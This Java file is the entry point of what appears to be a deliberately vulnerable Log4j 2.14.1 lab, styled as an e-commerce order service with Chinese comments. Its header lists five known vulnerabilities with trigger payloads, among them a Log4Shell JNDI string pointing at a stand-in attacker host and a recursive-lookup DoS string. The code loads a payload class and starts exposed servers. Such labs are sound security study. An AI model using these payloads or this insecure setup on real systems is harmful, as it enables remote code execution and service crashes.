package org.example;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import org.example.exploit.BadClass;

/**
 * 漏洞复现环境 — 电商订单处理系统
 *
 * ============================================================
 *  业务场景: B2C 电商平台 (如京东、天猫的后端订单服务)
 * ============================================================
 *
 * 系统架构:
 *   ┌──────────────────────────────────────────────┐
 *   │  VulnApplication (本应用)                     │
 *   │                                                │
 *   │  ┌──────────────────┐  ┌───────────────────┐  │
 *   │  │  WebServer :8080 │  │  SocketServer :4560│  │
 *   │  │  (订单 API)      │  │  (日志收集)        │  │
 *   │  └────────┬─────────┘  └────────┬──────────┘  │
 *   │           │                     │               │
 *   │           ▼                     ▼               │
 *   │  ┌─────────────────────────────────────────┐   │
 *   │  │  Log4j 2.14.1 (存在多个已知 CVE)        │   │
 *   │  └─────────────────────────────────────────┘   │
 *   └──────────────────────────────────────────────┘
 *
 * 可复现的安全漏洞:
 *
 *   [1] CVE-2021-44228 (Log4Shell) — CVSS 10.0
 *       触发: 用户输入包含 ${jndi:ldap://attacker:1389/evil}
 *       影响: JNDI 远程类加载 → 任意代码执行
 *       攻击面: 所有记录用户输入的日志点
 *
 *   [2] CVE-2021-45046 — JNDI 在 Pattern Layout 中的查找
 *       触发: 攻击者输入通过 MDC/ThreadContext 传递到 Pattern Layout
 *       影响: 绕过了 2.15.0 的部分修复
 *
 *   [3] CVE-2021-45105 — 递归查找 DoS
 *       触发: ${${::-${::-$${::-${::-...}}}}}
 *       影响: 无限递归导致 StackOverflowError → 服务崩溃
 *
 *   [4] 反序列化漏洞 (SocketServer)
 *       触发: 向 TCP 4560 端口发送恶意序列化对象
 *       影响: ObjectInputStream.readObject() → gadget chain → RCE
 *
 *   [5] CVE-2021-44832 — JDBC Appender JNDI 注入
 *       触发: 配置文件中的 JDBC Appender 使用 JNDI 数据源
 *       影响: 攻击者控制配置文件时可实现 RCE
 *
 * 硬编码的 BadClass 在 classpath 中 — 允许直接反序列化测试
 */
public class VulnApplication {
    private static final Logger LOG = LogManager.getLogger(VulnApplication.class);

    public static void main(String[] args) throws Exception {
        LOG.info("╔══════════════════════════════════════════════════════╗");
        LOG.info("║  Log4j 漏洞复现环境 — 电商订单处理系统               ║");
        LOG.info("║  Java: {} / Log4j: 2.14.1                            ║",
                System.getProperty("java.version"));
        LOG.info("╠══════════════════════════════════════════════════════╣");
        LOG.info("║  受影响的服务:                                       ║");
        LOG.info("║    WebServer      :8080  (订单 API)                  ║");
        LOG.info("║    SocketServer   :4560  (日志收集)                  ║");
        LOG.info("╠══════════════════════════════════════════════════════╣");
        LOG.info("║  可复现漏洞:                                         ║");
        LOG.info("║    [1] CVE-2021-44228 Log4Shell RCE                 ║");
        LOG.info("║    [2] CVE-2021-45046 Pattern JNDI                  ║");
        LOG.info("║    [3] CVE-2021-45105 递归 DoS                      ║");
        LOG.info("║    [4] SocketServer 反序列化 RCE                     ║");
        LOG.info("║    [5] CVE-2021-44832 JDBC JNDI                     ║");
        LOG.info("╚══════════════════════════════════════════════════════╝");

        // BadClass 在 classpath 中 — 方便 SocketServer 反序列化验证
        LOG.info("[环境] 载荷类已就绪: {}", BadClass.class.getName());

        // 启动 SocketServer (集中式日志收集服务)
        Log4jSocketServer socketServer = new Log4jSocketServer(4560);
        socketServer.start();

        // 启动 WebServer (电商订单 API)
        WebServer webServer = new WebServer(8080);
        webServer.start();

        // 优雅关闭
        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            LOG.info("正在关闭服务...");
            socketServer.stop();
            webServer.stop();
        }));

        LOG.info("========================================");
        LOG.info("  漏洞复现环境就绪,等待攻击...");
        LOG.info("  按 Ctrl+C 停止");
        LOG.info("========================================");

        Thread.currentThread().join();
    }
}
